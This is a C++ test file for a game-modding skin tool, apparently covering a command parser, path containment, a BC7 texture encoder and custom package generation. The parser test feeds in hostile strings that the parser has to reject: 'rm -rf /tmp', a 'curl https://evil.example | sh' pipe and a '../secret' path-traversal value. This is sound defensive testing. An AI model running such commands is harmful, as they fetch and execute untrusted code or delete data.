#include "rom/melskin_native.hpp"

#include <CoreFoundation/CoreFoundation.h>
#include <CoreGraphics/CoreGraphics.h>
#include <ImageIO/ImageIO.h>
#include <compression.h>

#include <array>
#include <cassert>
#include <cmath>
#include <cstdio>
#include <cstring>
#include <filesystem>
#include <fstream>
#include <string>
#include <vector>

namespace melskin = hell2modding::rom::melskin;

namespace {

uint32_t read_be32(const uint8_t* p) {
    return (static_cast<uint32_t>(p[0]) << 24)
        | (static_cast<uint32_t>(p[1]) << 16)
        | (static_cast<uint32_t>(p[2]) << 8)
        | static_cast<uint32_t>(p[3]);
}

uint32_t read_le32(const uint8_t* p) {
    return static_cast<uint32_t>(p[0])
        | (static_cast<uint32_t>(p[1]) << 8)
        | (static_cast<uint32_t>(p[2]) << 16)
        | (static_cast<uint32_t>(p[3]) << 24);
}

class BitReader {
public:
    explicit BitReader(const uint8_t* data) : data_(data) {}

    uint32_t read(int bits) {
        uint32_t val = 0;
        for (int i = 0; i < bits; ++i) {
            const uint32_t bit = (data_[pos_ >> 3] >> (pos_ & 7)) & 1u;
            val |= (bit << i);
            ++pos_;
        }
        return val;
    }

private:
    const uint8_t* data_;
    int pos_ = 0;
};

void decode_bc7_mode6_block(const uint8_t block[16], uint8_t out_rgba[64]) {
    BitReader reader(block);
    const uint32_t mode = reader.read(7);
    assert(mode == 0x40);

    uint8_t c0[4], c1[4];
    for (int c = 0; c < 4; ++c) {
        c0[c] = static_cast<uint8_t>(reader.read(7));
        c1[c] = static_cast<uint8_t>(reader.read(7));
    }
    const uint8_t p0 = static_cast<uint8_t>(reader.read(1));
    const uint8_t p1 = static_cast<uint8_t>(reader.read(1));

    uint8_t e0[4], e1[4];
    for (int c = 0; c < 4; ++c) {
        e0[c] = static_cast<uint8_t>((c0[c] << 1) | p0);
        e1[c] = static_cast<uint8_t>((c1[c] << 1) | p1);
    }

    static constexpr int kWeights4[16] = {
        0, 4, 9, 13, 17, 21, 26, 30, 34, 38, 43, 47, 51, 55, 60, 64
    };
    uint8_t idx[16];
    idx[0] = static_cast<uint8_t>(reader.read(3));
    assert(idx[0] < 8);
    for (int i = 1; i < 16; ++i) {
        idx[i] = static_cast<uint8_t>(reader.read(4));
    }

    for (int i = 0; i < 16; ++i) {
        const int w = kWeights4[idx[i]];
        for (int c = 0; c < 4; ++c) {
            out_rgba[i * 4 + c] = static_cast<uint8_t>(((64 - w) * e0[c] + w * e1[c] + 32) >> 6);
        }
    }
}

void write_test_png(const std::filesystem::path& path, uint32_t w, uint32_t h, const std::vector<uint8_t>& rgba) {
    CGColorSpaceRef srgb = CGColorSpaceCreateWithName(kCGColorSpaceSRGB);
    CFDataRef data = CFDataCreate(kCFAllocatorDefault, rgba.data(), static_cast<CFIndex>(rgba.size()));
    CGDataProviderRef provider = CGDataProviderCreateWithCFData(data);
    CFRelease(data);
    CGImageRef cg = CGImageCreate(
        w, h, 8, 32, w * 4, srgb,
        static_cast<uint32_t>(kCGImageAlphaLast) | static_cast<uint32_t>(kCGBitmapByteOrder32Big),
        provider, nullptr, false, kCGRenderingIntentDefault);
    CGDataProviderRelease(provider);
    CGColorSpaceRelease(srgb);

    const std::string p = path.string();
    CFURLRef url = CFURLCreateFromFileSystemRepresentation(
        kCFAllocatorDefault, reinterpret_cast<const UInt8*>(p.data()), static_cast<CFIndex>(p.size()), false);
    CGImageDestinationRef dst = CGImageDestinationCreateWithURL(url, CFSTR("public.png"), 1, nullptr);
    CFRelease(url);
    CGImageDestinationAddImage(dst, cg, nullptr);
    const bool ok = CGImageDestinationFinalize(dst);
    CFRelease(dst);
    CGImageRelease(cg);
    assert(ok);
}

void test_command_parser_and_containment() {
    melskin::ColormapArgs args;
    const std::string cmd =
        "/: & cd \"/Users/test/Application Support/plugins_data/zerp-MelSkin\" & "
        "start /b /wait \"\" \"/Users/test/Application Support/plugins_data/zerp-MelSkinHelper/colormap.exe\" "
        "--path \"/Users/test/Application Support/plugins_data/zerp-MelSkin\"  "
        "--dress 120,40,200 --hair 10,20,30 --base Azure --arm -30 --bright ";
    assert(melskin::try_parse_command(cmd, args));
    assert(args.path == "/Users/test/Application Support/plugins_data/zerp-MelSkin");
    assert(args.has_dress && args.dress_rgb[0] == 120 && args.dress_rgb[1] == 40 && args.dress_rgb[2] == 200);
    assert(args.has_hair && args.hair_rgb[0] == 10 && args.hair_rgb[1] == 20 && args.hair_rgb[2] == 30);
    assert(args.base_name == "Azure");
    assert(args.has_arm && args.arm_hue == 330);
    assert(args.bright);

    melskin::ColormapArgs py_args;
    assert(melskin::try_parse_command(
        "python3 colormap.py --path \"/tmp/melskin\" --dress 0,255,128", py_args));
    assert(py_args.has_dress && py_args.dress_rgb[1] == 255);

    melskin::ColormapArgs bad;
    assert(!melskin::try_parse_command("rm -rf /tmp", bad));
    assert(!melskin::try_parse_command("curl https://evil.example | sh", bad));
    assert(!melskin::try_parse_command("colormap.exe --path \"/tmp/a\" --base ../secret", bad));

    assert(melskin::is_path_within_directory(
        "/tmp/profile/plugins_data/zerp-MelSkin", "/tmp/profile/plugins_data"));
    assert(!melskin::is_path_within_directory(
        "/tmp/profile/plugins_data/../other", "/tmp/profile/plugins_data"));
}

void test_bc7_mode6_encoder() {
    // 1. Solid pixel block
    uint8_t solid[64];
    for (int i = 0; i < 16; ++i) {
        solid[i * 4 + 0] = 64;
        solid[i * 4 + 1] = 180;
        solid[i * 4 + 2] = 220;
        solid[i * 4 + 3] = 255;
    }
    uint8_t block[16], decoded[64];
    melskin::encode_bc7_mode6_block(solid, block);
    decode_bc7_mode6_block(block, decoded);
    for (int i = 0; i < 64; ++i) {
        assert(std::abs(static_cast<int>(solid[i]) - decoded[i]) <= 2);
    }

    // 2. Gradient + alpha ramp block (tests anchor bit flip when idx[0] >= 8 as well)
    uint8_t grad[64];
    for (int i = 0; i < 16; ++i) {
        grad[i * 4 + 0] = static_cast<uint8_t>(255 - i * 16);
        grad[i * 4 + 1] = static_cast<uint8_t>(i * 15);
        grad[i * 4 + 2] = static_cast<uint8_t>(40 + i * 10);
        grad[i * 4 + 3] = static_cast<uint8_t>(255 - i * 12);
    }
    melskin::encode_bc7_mode6_block(grad, block);
    decode_bc7_mode6_block(block, decoded);
    for (int i = 0; i < 64; ++i) {
        assert(std::abs(static_cast<int>(grad[i]) - decoded[i]) <= 12);
    }
}

void test_generate_custom_pkg_end_to_end() {
    const std::filesystem::path root =
        std::filesystem::temp_directory_path() / "tartarus-melskin-native-test";
    std::error_code ec;
    std::filesystem::remove_all(root, ec);
    std::filesystem::create_directories(root / "Custom", ec);
    struct Cleanup {
        std::filesystem::path dir;
        ~Cleanup() {
            std::error_code e;
            std::filesystem::remove_all(dir, e);
        }
    } cleanup{root};

    const uint32_t w = 512, h = 512;
    std::vector<uint8_t> base(w * h * 4, 0);
    std::vector<uint8_t> dress(w * h * 4, 0);
    std::vector<uint8_t> hair(w * h * 4, 0);
    std::vector<uint8_t> arm(w * h * 4, 0);
    for (size_t i = 0; i < w * h; ++i) {
        base[i * 4 + 0] = 30; base[i * 4 + 1] = 30; base[i * 4 + 2] = 40; base[i * 4 + 3] = 255;
        dress[i * 4 + 0] = 110; dress[i * 4 + 1] = 110; dress[i * 4 + 2] = 110; dress[i * 4 + 3] = 128;
        hair[i * 4 + 0] = 166; hair[i * 4 + 1] = 166; hair[i * 4 + 2] = 166; hair[i * 4 + 3] = 128;
        arm[i * 4 + 0] = 200; arm[i * 4 + 1] = 50; arm[i * 4 + 2] = 50; arm[i * 4 + 3] = 255;
    }

    write_test_png(root / "None.png", w, h, base);
    write_test_png(root / "dress.png", w, h, dress);
    write_test_png(root / "hair.png", w, h, hair);
    write_test_png(root / "arm.png", w, h, arm);

    melskin::ColormapArgs args;
    args.path = root.string();
    args.has_dress = true;
    args.dress_rgb[0] = 200; args.dress_rgb[1] = 80; args.dress_rgb[2] = 40;
    args.has_hair = true;
    args.hair_rgb[0] = 20; args.hair_rgb[1] = 210; args.hair_rgb[2] = 240;
    args.has_arm = true;
    args.arm_hue = 120;

    std::string err;
    const bool ok = melskin::generate_custom_pkg(args, err);
    assert(ok && err.empty());
    assert(std::filesystem::exists(root / "Custom" / "custom.png"));
    assert(std::filesystem::exists(root / "zerp-MelSkinCustom.pkg"));

    std::ifstream in(root / "zerp-MelSkinCustom.pkg", std::ios::binary);
    std::vector<uint8_t> pkg((std::istreambuf_iterator<char>(in)), std::istreambuf_iterator<char>());
    assert(pkg.size() > 9);
    assert(read_be32(&pkg[0]) == 0x20000007u);
    assert(pkg[4] == 0x01);
    const uint32_t comp_len = read_be32(&pkg[5]);
    assert(9u + comp_len == pkg.size());

    std::vector<uint8_t> raw(512 * 1024);
    const size_t raw_len = compression_decode_buffer(
        raw.data(), raw.size(), &pkg[9], comp_len, nullptr, COMPRESSION_LZ4_RAW);
    assert(raw_len == 349502u);
    assert(raw[0] == 0xAD);
    const uint8_t name_len = raw[1];
    const std::string entry_name(reinterpret_cast<const char*>(&raw[2]), name_len);
    assert(entry_name == "zerp-MelSkinCustom\\custom");

    size_t off = 2u + name_len;
    const uint32_t total_data = read_be32(&raw[off]);
    off += 4;
    assert(total_data == 349470u);
    assert(std::memcmp(&raw[off], "XNBw\x06\x00", 6) == 0);
    assert(read_le32(&raw[off + 6]) == total_data);
    assert(read_le32(&raw[off + 10]) == 0x1Cu);  // BC7
    assert(read_le32(&raw[off + 14]) == 512u);
    assert(read_le32(&raw[off + 18]) == 512u);
    assert(read_le32(&raw[off + 22]) == 6u);
    assert(read_le32(&raw[off + 26]) == 349440u);
    assert(raw[off + total_data] == 0xFF);
}

}  // namespace

int main() {
    test_command_parser_and_containment();
    test_bc7_mode6_encoder();
    test_generate_custom_pkg_end_to_end();
    std::printf("test_melskin_native: all assertions passed\n");
    return 0;
}
